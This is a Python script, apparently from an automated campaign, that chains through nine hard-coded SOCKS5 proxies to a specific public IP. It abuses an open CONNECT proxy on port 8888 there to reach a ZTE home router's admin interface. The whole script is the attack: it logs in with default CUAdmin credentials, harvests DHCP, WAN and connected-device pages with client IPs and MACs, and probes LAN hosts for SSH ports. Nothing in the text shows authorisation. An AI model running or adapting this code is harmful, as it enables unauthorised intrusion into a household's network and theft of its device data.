#!/usr/bin/env python3
"""Intent 9452 (resume of 9431/9393): runner-vantage 8888 -> CONNECT 192.168.1.1:80
ONT session chain on ONE keep-alive socket, ported onto the ssh_probe_9308
pre-send / same-socket socket-reuse pattern.

Per opened 8888 window (SOCKS5 hop -> 124.64.9.117:8888):
  1. CONNECT 192.168.1.1:80  (read 'HTTP/1.1 200 Connection established')
  2. same socket, keep-alive, NO re-CONNECT:
       GET /  (token Frm_Loginchecktoken / ZTE fingerprint: gb2312,
               10980B login form, Set-Cookie SID)
       POST / (CUAdmin/CUAdmin single attempt; capped globally to avoid
               ONT account lockout -> never repeat a wrong password)
       POST /menu_BJ.gch (menuSucc=status|network)
       POST / (menuSucc=status|network|manager|diagnosis)
       GET /getpage.gch?pid=1002|1001, /dhcpinfo.gch, /wan.gch, /devlist.gch,
           /status.gch, /basicinfo.gch,
           /register.gch?fNum=1&isRegister=1&withCUHtml=0
  3. control (same hop, fresh SOCKS socket): CONNECT 127.0.0.1:1 -> expect 39B
     '200 Connection established' (destination-agnostic synthesis control)
  4. if the DHPC client list yields LAN IPs, probe 22/2222/10022/31017 with
     8888 CONNECT once each (SSH surface candidates).

Also: a hop-free (direct) poller to 124.64.9.117:8888 to record window-open
statistics without a SOCKS hop.  Read-only: GET/POST login + pages only.
"""
import hashlib
import json
import os
import random
import re
import socket
import struct
import sys
import threading
import time
import urllib.parse

TARGET_IP = "124.64.9.117"
TARGET_PORT = 8888
ONT = "192.168.1.1"
ONT_PORT = 80
HOPS = ["8.130.90.177:999", "47.91.29.151:8585", "47.116.126.57:1080",
        "139.224.195.153:8000", "39.102.213.50:9080", "8.148.24.225:4000",
        "121.43.154.123:80", "47.238.134.126:9098", "8.130.54.67:3129"]

DEADLINE_S = float(os.environ.get("DEADLINE_S", "1200"))
OUTER_TIMEOUT = float(os.environ.get("OUTER_TIMEOUT", "6"))
HEAD_TIMEOUT = float(os.environ.get("HEAD_TIMEOUT", "6"))
REQ_TIMEOUT = float(os.environ.get("REQ_TIMEOUT", "3.0"))
CHAIN_BUDGET = float(os.environ.get("CHAIN_BUDGET", "14"))
BURST_K = int(os.environ.get("BURST_K", "12"))
STAGGER_MS = float(os.environ.get("STAGGER_MS", "5"))
MAX_ACTIVE = int(os.environ.get("MAX_ACTIVE", "96"))
LOGIN_CAP = int(os.environ.get("LOGIN_CAP", "3"))
DIRECT_THREADS = int(os.environ.get("DIRECT_THREADS", "4"))

NONCE = "I9452_%d" % int(time.time())
BASE = os.path.dirname(os.path.abspath(__file__)) if "__file__" in globals() else os.getcwd()
OUT_JSONL = os.environ.get("OUT_JSONL", os.path.join(BASE, "results_9452.jsonl"))
T0 = time.monotonic()
GLOBAL_DEADLINE = T0 + DEADLINE_S

LOCK = threading.Lock()
_EMIT_LOCK = threading.Lock()
STATS = {"bursts": 0, "socks_ok": 0, "http_200": 0, "control_200": 0,
         "control_39b": 0, "zte_fp": 0, "token_ok": 0, "login_tried": 0,
         "login_ok": 0, "sid_ok": 0, "dhcp_found": 0, "page_ok": 0,
         "direct_attempts": 0, "direct_open": 0,
         "per_hop": {}, "banners": {}, "errors": {}}
_active = [0]
_login_used = [0]
_dhcp_ips = set()


def utc():
    return time.strftime("%H:%M:%S", time.gmtime())


def emit_row(row):
    with _EMIT_LOCK:
        print("J9452 " + json.dumps(row, ensure_ascii=False)[:5000], flush=True)
    try:
        with open(OUT_JSONL, "a") as f:
            f.write(json.dumps(row, ensure_ascii=False) + "\n")
    except Exception:
        pass


def bump_stats(key, hop=None):
    with LOCK:
        STATS[key] = STATS.get(key, 0) + 1
        if hop:
            p = STATS["per_hop"].setdefault(hop, {})
            p[key] = p.get(key, 0) + 1


def recvn(s, n, t):
    d = b""
    s.settimeout(t)
    end = time.time() + t
    while len(d) < n and time.time() < end:
        try:
            x = s.recv(n - len(d))
        except Exception:
            break
        if not x:
            break
        d += x
    return d


def socks5_open(hop, timeout=OUTER_TIMEOUT):
    host, port = hop.rsplit(":", 1)
    s = socket.create_connection((host, int(port)), timeout=min(timeout, 6.0))
    s.settimeout(timeout)
    s.sendall(b"\x05\x01\x00")
    if recvn(s, 2, timeout) != b"\x05\x00":
        s.close()
        raise OSError("greet")
    s.sendall(b"\x05\x01\x00\x01" + socket.inet_aton(TARGET_IP) +
              struct.pack("!H", TARGET_PORT))
    hd = recvn(s, 4, timeout)
    if len(hd) < 4:
        s.close()
        raise OSError("srep-short")
    if hd[1] != 0:
        s.close()
        raise OSError("srep%d" % hd[1])
    if hd[3] == 1:
        recvn(s, 6, timeout)
    elif hd[3] == 3:
        n = recvn(s, 1, timeout)
        if n:
            recvn(s, n[0] + 2, timeout)
    elif hd[3] == 4:
        recvn(s, 18, timeout)
    return s


def read_head(s, timeout):
    """read until \r\n\r\n; return (head_bytes, rest_bytes, raw_len)."""
    buf = b""
    end = time.time() + timeout
    while b"\r\n\r\n" not in buf and len(buf) < 65536 and time.time() < end:
        s.settimeout(max(0.05, end - time.time()))
        try:
            c = s.recv(4096)
        except (socket.timeout, TimeoutError):
            break
        except OSError:
            break
        if not c:
            break
        buf += c
    if b"\r\n\r\n" not in buf:
        return None, buf, len(buf)
    head, sep, rest = buf.partition(b"\r\n\r\n")
    return head, rest, len(buf)


def parse_headers(head):
    lines = head.decode("latin1", "replace").split("\r\n")
    first = lines[0] if lines else ""
    hm = {}
    for ln in lines[1:]:
        if ":" in ln:
            k, v = ln.split(":", 1)
            hm.setdefault(k.strip().lower(), []).append(v.strip())
    return first, hm


def recv_body(s, hm, rest, timeout):
    cl = hm.get("content-length")
    te = (hm.get("transfer-encoding") or [""])[0].lower()
    if cl:
        try:
            n = int(cl[0])
        except Exception:
            return rest
        end = time.time() + timeout
        while len(rest) < n and time.time() < end:
            s.settimeout(max(0.05, end - time.time()))
            try:
                d = s.recv(65536)
            except (socket.timeout, TimeoutError):
                break
            except OSError:
                break
            if not d:
                break
            rest += d
        return rest[:n]
    if "chunked" in te:
        # crude: capture what arrives until terminator or timeout
        end = time.time() + timeout
        while b"\r\n0\r\n" not in rest and time.time() < end and len(rest) < 131072:
            s.settimeout(max(0.05, end - time.time()))
            try:
                d = s.recv(65536)
            except (socket.timeout, TimeoutError):
                break
            except OSError:
                break
            if not d:
                break
            rest += d
        return rest
    # no length: read until EOF or short timeout
    end = time.time() + timeout
    while time.time() < end and len(rest) < 131072:
        s.settimeout(max(0.05, end - time.time()))
        try:
            d = s.recv(65536)
        except (socket.timeout, TimeoutError):
            break
        except OSError:
            break
        if not d:
            break
        rest += d
    return rest


def http_roundtrip(s, req_bytes, timeout=REQ_TIMEOUT):
    s.sendall(req_bytes)
    head, rest, raw_len = read_head(s, timeout)
    if head is None:
        return None, {}, rest, len(rest) + raw_len
    first, hm = parse_headers(head)
    body = recv_body(s, hm, rest, timeout)
    return first, hm, body, raw_len + len(body)


def make_req(method, path, cookie=None, body=None, referer="http://192.168.1.1/"):
    hdr = ["%s %s HTTP/1.1" % (method, path), "Host: " + ONT,
           "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)",
           "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
           "Accept-Language: zh-CN,zh;q=0.9", "Accept-Encoding: identity",
           "Referer: " + referer,
           "X-Probe-Nonce: " + NONCE]
    if cookie:
        hdr.append("Cookie: " + cookie)
    if method == "POST":
        hdr.append("Content-Type: application/x-www-form-urlencoded")
        hdr.append("Origin: http://192.168.1.1")
        hdr.append("Content-Length: %d" % len(body or b""))
    hdr.append("Connection: keep-alive")
    out = ("\r\n".join(hdr) + "\r\n\r\n").encode()
    if body:
        out += body
    return out


def preview(body, n=300):
    try:
        t = (body or b"").decode("gb2312", "replace")
    except Exception:
        t = (body or b"").decode("latin1", "replace")
    t = re.sub(r"\s+", " ", t)
    return t[:n]


def sha16(body):
    return hashlib.sha256(body or b"").hexdigest()[:16]


def cookies_from(hm):
    out = []
    for c in hm.get("set-cookie", []) if hm else []:
        kv = c.split(";")[0]
        if "=" in kv and kv.split("=", 1)[1] not in ("", "deleted"):
            out.append(kv.strip())
    return out


def step_rec(name, first, hm, body):
    return {"s": name,
            "st": (first or "")[:48],
            "len": len(body or b""),
            "sha": sha16(body),
            "setck": cookies_from(hm),
            "conn": (hm.get("connection") or [None])[0],
            "prev": preview(body)}


def try_login(s, cookie_hdr, token, row):
    """single CUAdmin login attempt; capped globally (no repeat on error)."""
    with LOCK:
        if _login_used[0] >= LOGIN_CAP:
            return None, None, None, "cap"
        _login_used[0] += 1
        STATS["login_tried"] = STATS.get("login_tried", 0) + 1
    rand = random.randint(10000000, 99999999)
    ph = hashlib.sha256(("CUAdmin" + str(rand)).encode()).hexdigest()
    fields = {"_cu_url": "1", "Frm_Loginchecktoken": token, "Frm_Logintoken": "0",
              "Right": "1", "Username": "CUAdmin", "UserRandomNum": str(rand),
              "Password": ph, "action": "login", "accountType": "adm"}
    bdy = urllib.parse.urlencode(list(fields.items())).encode()
    first, hm, body, _ = http_roundtrip(s, make_req("POST", "/", cookie=cookie_hdr,
                                                     body=bdy), REQ_TIMEOUT)
    return first, hm, body, None


def parse_dhcp(body, row):
    t = (body or b"").decode("gb2312", "replace")
    ips = re.findall(r"\b192\.168\.1\.\d{1,3}\b", t)
    macs = re.findall(r"\b(?:[0-9A-Fa-f]{2}[:-]){5}[0-9A-Fa-f]{2}\b", t)
    if ips or macs:
        row["dhcp_ips"] = sorted(set(ips))[:40]
        row["dhcp_macs"] = sorted(set(macs))[:40]
        with LOCK:
            STATS["dhcp_found"] = STATS.get("dhcp_found", 0) + 1
            for ip in ips:
                _dhcp_ips.add(ip)
        return True
    return False


def run_chain(s, hop, row, direct=False):
    """The ONT session chain on the already-opened CONNECT tunnel socket."""
    steps = row["steps"] = []
    ck = {}

    def addc(hm):
        for kv in cookies_from(hm):
            if "=" in kv:
                k, v = kv.split("=", 1)
                ck[k] = v

    def chdr():
        return "; ".join("%s=%s" % kv for kv in ck.items())

    t_chain = time.time()
    # 1) GET /
    first, hm, body, _ = http_roundtrip(s, make_req("GET", "/"), REQ_TIMEOUT)
    steps.append(step_rec("GET /", first, hm, body))
    if not first or " 200" not in first:
        row["fail"] = "root:" + str(first)[:40]
        return row
    addc(hm)
    text = (body or b"").decode("gb2312", "replace")
    tok_match = re.search(r'Frm_Loginchecktoken"\)\.value\s*=\s*"([^"]+)"', text)
    tok2 = re.search(r'Frm_Loginchecktoken[^"=]{0,40}=\s*"([^"]+)"', text)
    token = (tok_match.group(1) if tok_match else (tok2.group(1) if tok2 else ""))
    row["token"] = token
    row["is_zte"] = bool(token) or ("gb2312" in (body or b"").decode("latin1", "replace").lower()) \
        or ("ZXHN" in text) or ("Frm_Loginchecktoken" in text)
    row["root_len"] = len(body or b"")
    if row["is_zte"]:
        bump_stats("zte_fp", hop)
    if token:
        bump_stats("token_ok", hop)
        row["login_ok"] = None
    # 2) login only when ZTE login form with token (single attempt, capped)
    if token:
        first, hm, body, err = try_login(s, chdr(), token, row)
        if err == "cap":
            steps.append({"s": "POST / login", "skipped": "login_cap"})
        else:
            steps.append(step_rec("POST / login", first, hm, body))
            addc(hm)
            bt = (body or b"").decode("gb2312", "replace")
            row["login_ok"] = ("密码错误" not in bt) and ("User name or password" not in bt) \
                and (first is not None)
            if row["login_ok"]:
                bump_stats("login_ok", hop)
            else:
                row["fail"] = "PASSWORD_WRONG"
        row["sid"] = ck.get("SID", "")
        if row["sid"]:
            bump_stats("sid_ok", hop)
    # 3) menu_BJ.gch POST (menuSucc) - same socket
    for mm in ["status", "network"]:
        if time.time() - t_chain > CHAIN_BUDGET:
            break
        bdy = urllib.parse.urlencode({"logout": "", "menuSucc": mm}).encode()
        first, hm, body, _ = http_roundtrip(
            s, make_req("POST", "/menu_BJ.gch", cookie=chdr(), body=bdy), REQ_TIMEOUT)
        steps.append(step_rec("POST /menu_BJ.gch " + mm, first, hm, body))
        addc(hm)
        if not first:
            break
    # 4) POST / menuSucc routing (fact #2865)
    for mm in ["status", "network", "manager", "diagnosis"]:
        if time.time() - t_chain > CHAIN_BUDGET:
            break
        bdy = urllib.parse.urlencode({"logout": "", "menuSucc": mm}).encode()
        first, hm, body, _ = http_roundtrip(
            s, make_req("POST", "/", cookie=chdr(), body=bdy), REQ_TIMEOUT)
        steps.append(step_rec("POST / menuSucc=" + mm, first, hm, body))
        addc(hm)
        if not first:
            break
    # 5) data pages (read-only)
    pages = ["/getpage.gch?pid=1002", "/getpage.gch?pid=1001", "/dhcpinfo.gch",
             "/wan.gch", "/devlist.gch", "/status.gch", "/basicinfo.gch",
             "/register.gch?fNum=1&isRegister=1&withCUHtml=0"]
    for p in pages:
        if time.time() - t_chain > CHAIN_BUDGET:
            break
        first, hm, body, _ = http_roundtrip(s, make_req("GET", p, cookie=chdr()), REQ_TIMEOUT)
        steps.append(step_rec("GET " + p, first, hm, body))
        addc(hm)
        if not first:
            row["fail"] = "page_noresp:" + p
            break
        bump_stats("page_ok", hop)
        if "dhcp" in p.lower() or "devlist" in p.lower():
            parse_dhcp(body, row)
    row["t_chain"] = round(time.time() - t_chain, 2)
    row["sid_after"] = ck.get("SID", "")
    return row


def tunnel_open(hop, timeout=OUTER_TIMEOUT):
    """open a fresh 8888 tunnel carrier: SOCKS5 hop, or direct if hop=='direct'."""
    if hop == "direct":
        s = socket.create_connection((TARGET_IP, TARGET_PORT), timeout=min(timeout, 6.0))
        s.settimeout(timeout)
        return s
    return socks5_open(hop, timeout)


def ssh_surface_probe(hop, ips, row):
    """if a DHCP list appeared: probe 22/2222/10022/31017 with 8888 CONNECT once."""
    out = []
    for ip in ips[:3]:
        for port in (22, 2222, 10022, 31017):
            if time.monotonic() >= GLOBAL_DEADLINE:
                break
            try:
                s2 = tunnel_open(hop)
            except Exception as e:
                out.append({"ip": ip, "port": port, "err": type(e).__name__})
                continue
            try:
                s2.sendall(("CONNECT %s:%d HTTP/1.1\r\nHost: %s:%d\r\n\r\n"
                            % (ip, port, ip, port)).encode())
                head, rest, raw_len = read_head(s2, 3.0)
                first = head.split(b"\r\n", 1)[0].decode("latin1", "replace") if head else ""
                banner = rest
                if head is not None and " 200" in first:
                    end = time.time() + 2.5
                    while b"\n" not in banner and len(banner) < 2048 and time.time() < end:
                        s2.settimeout(max(0.05, end - time.time()))
                        try:
                            d = s2.recv(1024)
                        except Exception:
                            break
                        if not d:
                            break
                        banner += d
                out.append({"ip": ip, "port": port, "head": first[:60],
                            "hdrlen": raw_len, "banner_len": len(banner),
                            "banner": banner[:120].decode("latin1", "replace")})
            except Exception as e:
                out.append({"ip": ip, "port": port, "err": type(e).__name__})
            finally:
                try:
                    s2.close()
                except Exception:
                    pass
    row["ssh_probe"] = out
    return row


def control_probe(hop, row):
    """same hop, fresh SOCKS socket: CONNECT 127.0.0.1:1 (closed) expects 39B 200."""
    try:
        s2 = socks5_open(hop)
    except Exception as e:
        row["control"] = {"err": type(e).__name__}
        return row
    try:
        s2.sendall(b"CONNECT 127.0.0.1:1 HTTP/1.1\r\nHost: 127.0.0.1:1\r\n\r\n")
        head, rest, raw_len = read_head(s2, 3.0)
        first = head.split(b"\r\n", 1)[0].decode("latin1", "replace") if head else ""
        row["control"] = {"first": first[:80], "hdrlen": raw_len, "rest_len": len(rest)}
        if head is not None and " 200" in first:
            bump_stats("control_200", hop)
            if raw_len <= 45:
                bump_stats("control_39b", hop)
    except Exception as e:
        row["control"] = {"err": type(e).__name__}
    finally:
        try:
            s2.close()
        except Exception:
            pass
    return row


def run_window(hop, sock, direct=False):
    row = {"intent": 9452, "kind": "window", "hop": hop, "direct": direct,
           "ts": utc(), "nonce": NONCE}
    try:
        t0 = time.time()
        sock.sendall(("CONNECT %s:%d HTTP/1.1\r\nHost: %s:%d\r\n"
                      "Proxy-Connection: keep-alive\r\n\r\n"
                      % (ONT, ONT_PORT, ONT, ONT_PORT)).encode())
        head, rest, raw_len = read_head(sock, HEAD_TIMEOUT)
        row["t_head"] = round(time.time() - t0, 3)
        first = head.split(b"\r\n", 1)[0].decode("latin1", "replace") if head else ""
        row["head_first"] = first[:120]
        row["hdrlen"] = raw_len
        if head is None:
            row["kind"] = "no_head"
            bump_stats("socks_ok", hop)
            emit_row(row)
            return
        if " 200" not in first:
            row["kind"] = "non200"
            bump_stats("socks_ok", hop)
            emit_row(row)
            return
        bump_stats("http_200", hop)
        # any body bytes already after the header are dropped for HTTP chain
        try:
            sock.settimeout(0.01)
            extra = sock.recv(4096)
            if extra:
                row["after_header_len"] = len(extra)
                row["after_header_hex"] = extra[:64].hex()
        except Exception:
            pass
        run_chain(sock, hop, row, direct=direct)
        # same-hop control (fresh socket) for synthesis comparison
        if not direct and hop in HOPS:
            try:
                control_probe(hop, row)
            except Exception:
                pass
        if row.get("dhcp_ips"):
            ssh_surface_probe(hop, row["dhcp_ips"], row)
        row["kind"] = "chain_done"
        emit_row(row)
    except Exception as exc:
        row["kind"] = "error"
        row["error"] = "%s: %s" % (type(exc).__name__, str(exc)[:160])
        with LOCK:
            STATS["errors"][type(exc).__name__] = \
                STATS["errors"].get(type(exc).__name__, 0) + 1
        emit_row(row)
    finally:
        try:
            sock.close()
        except Exception:
            pass
        with LOCK:
            _active[0] = max(0, _active[0] - 1)


def hop_worker(hop):
    while time.monotonic() < GLOBAL_DEADLINE:
        with LOCK:
            STATS["bursts"] += 1
            STATS["per_hop"].setdefault(hop, {"bursts": 0})
            STATS["per_hop"][hop]["bursts"] += 1
        with LOCK:
            if _active[0] >= MAX_ACTIVE:
                time.sleep(0.05)
                continue
        opened = [None] * BURST_K

        def try_open(slot):
            try:
                if STAGGER_MS:
                    time.sleep((slot * STAGGER_MS) / 1000.0)
                opened[slot] = socks5_open(hop)
            except Exception:
                pass

        ths = [threading.Thread(target=try_open, args=(i,), daemon=True)
               for i in range(BURST_K)]
        for t in ths:
            t.start()
        for t in ths:
            t.join(timeout=OUTER_TIMEOUT + 4)
        got = [s for s in opened if s is not None]
        if got:
            for s in got:
                with LOCK:
                    _active[0] += 1
                t = threading.Thread(target=run_window, args=(hop, s),
                                     daemon=True)
                t.start()
            time.sleep(0.03)
        else:
            time.sleep(0.08)


def direct_poller():
    """hop-free: poll 124.64.9.117:8888 directly (nonblocking connect)."""
    import select
    while time.monotonic() < GLOBAL_DEADLINE:
        s = socket.socket()
        s.setblocking(False)
        try:
            rc = s.connect_ex((TARGET_IP, TARGET_PORT))
            good = False
            if rc == 0:
                good = True
            else:
                _, w, _ = select.select([], [s], [], 0.05)
                if w:
                    good = (s.getsockopt(socket.SOL_SOCKET, socket.SO_ERROR) == 0)
        except Exception:
            good = False
        with LOCK:
            STATS["direct_attempts"] = STATS.get("direct_attempts", 0) + 1
        if not good:
            try:
                s.close()
            except Exception:
                pass
            continue
        with LOCK:
            STATS["direct_open"] = STATS.get("direct_open", 0) + 1
            if _active[0] >= MAX_ACTIVE:
                _active[0] = _active[0]
        bump_stats("socks_ok", "direct")
        print("DIRECT_OPEN", utc(), flush=True)
        s.setblocking(True)
        s.settimeout(4.0)
        with LOCK:
            _active[0] += 1
        run_window("direct", s, direct=True)


def summarize():
    recs = []
    try:
        for line in open(OUT_JSONL):
            try:
                recs.append(json.loads(line))
            except Exception:
                pass
    except Exception:
        pass
    chains = [r for r in recs if r.get("kind") == "chain_done"]
    zte_rows = [r for r in chains if r.get("is_zte")]
    dhcp_rows = [r for r in chains if r.get("dhcp_ips")]
    summary = {
        "intent": 9452, "nonce": NONCE, "hops": HOPS,
        "stats": STATS, "records": len(recs),
        "chains": len(chains), "zte_rows": len(zte_rows),
        "dhcp_rows": len(dhcp_rows),
        "control_summary": {
            "n": sum(1 for r in recs if isinstance(r.get("control"), dict)),
            "firsts": {},
        },
        "sample_chains": [{
            "hop": r.get("hop"), "direct": r.get("direct"),
            "head_first": r.get("head_first"), "hdrlen": r.get("hdrlen"),
            "is_zte": r.get("is_zte"), "token": r.get("token"),
            "login_ok": r.get("login_ok"), "sid": r.get("sid"),
            "dhcp_ips": r.get("dhcp_ips"), "dhcp_macs": r.get("dhcp_macs"),
            "control": r.get("control"), "t_chain": r.get("t_chain"),
            "fail": r.get("fail"),
            "steps": [{"s": st.get("s"), "st": st.get("st"), "len": st.get("len"),
                       "sha": st.get("sha"), "setck": st.get("setck"),
                       "prev": (st.get("prev") or "")[:180]}
                      for st in (r.get("steps") or [])][:24],
        } for r in chains[:25]],
        "zte_chains": [{
            "hop": r.get("hop"), "direct": r.get("direct"),
            "token": r.get("token"), "login_ok": r.get("login_ok"),
            "sid": r.get("sid"), "dhcp_ips": r.get("dhcp_ips"),
            "steps": [{"s": st.get("s"), "st": st.get("st"), "len": st.get("len"),
                       "sha": st.get("sha"), "setck": st.get("setck"),
                       "prev": (st.get("prev") or "")[:300]}
                      for st in (r.get("steps") or [])][:24],
            "ssh_probe": r.get("ssh_probe"),
        } for r in zte_rows[:10]],
        "dhcp_chains": [{
            "hop": r.get("hop"), "dhcp_ips": r.get("dhcp_ips"),
            "dhcp_macs": r.get("dhcp_macs"), "ssh_probe": r.get("ssh_probe"),
        } for r in dhcp_rows[:10]],
    }
    cs = summary["control_summary"]
    for r in recs:
        c = r.get("control")
        if isinstance(c, dict) and c.get("first"):
            key = "%s|hdrlen=%s|rest=%s" % (c.get("first"), c.get("hdrlen"),
                                            c.get("rest_len"))
            cs["firsts"][key] = cs["firsts"].get(key, 0) + 1
    print("SUMMARY_9452 " + json.dumps(summary, ensure_ascii=False)[:40000],
          flush=True)
    try:
        with open(os.path.join(BASE, "summary_9452.json"), "w") as f:
            json.dump(summary, f, ensure_ascii=False, indent=1)
    except Exception:
        pass


def main():
    print("START9452 " + json.dumps({
        "nonce": NONCE, "deadline_s": DEADLINE_S, "hops": HOPS,
        "burst_k": BURST_K, "outer_timeout": OUTER_TIMEOUT,
        "head_timeout": HEAD_TIMEOUT, "req_timeout": REQ_TIMEOUT,
        "chain_budget": CHAIN_BUDGET, "login_cap": LOGIN_CAP,
        "direct_threads": DIRECT_THREADS, "out": OUT_JSONL,
        "ts": utc()}, ensure_ascii=False), flush=True)
    threads = [threading.Thread(target=hop_worker, args=(hp,), daemon=True)
               for hp in HOPS]
    for _ in range(DIRECT_THREADS):
        threads.append(threading.Thread(target=direct_poller, daemon=True))
    for t in threads:
        t.start()
    for t in threads:
        t.join(timeout=max(1.0, GLOBAL_DEADLINE - time.monotonic() + 10))
    summarize()
    print("I9452_DONE", flush=True)


if __name__ == "__main__":
    main()
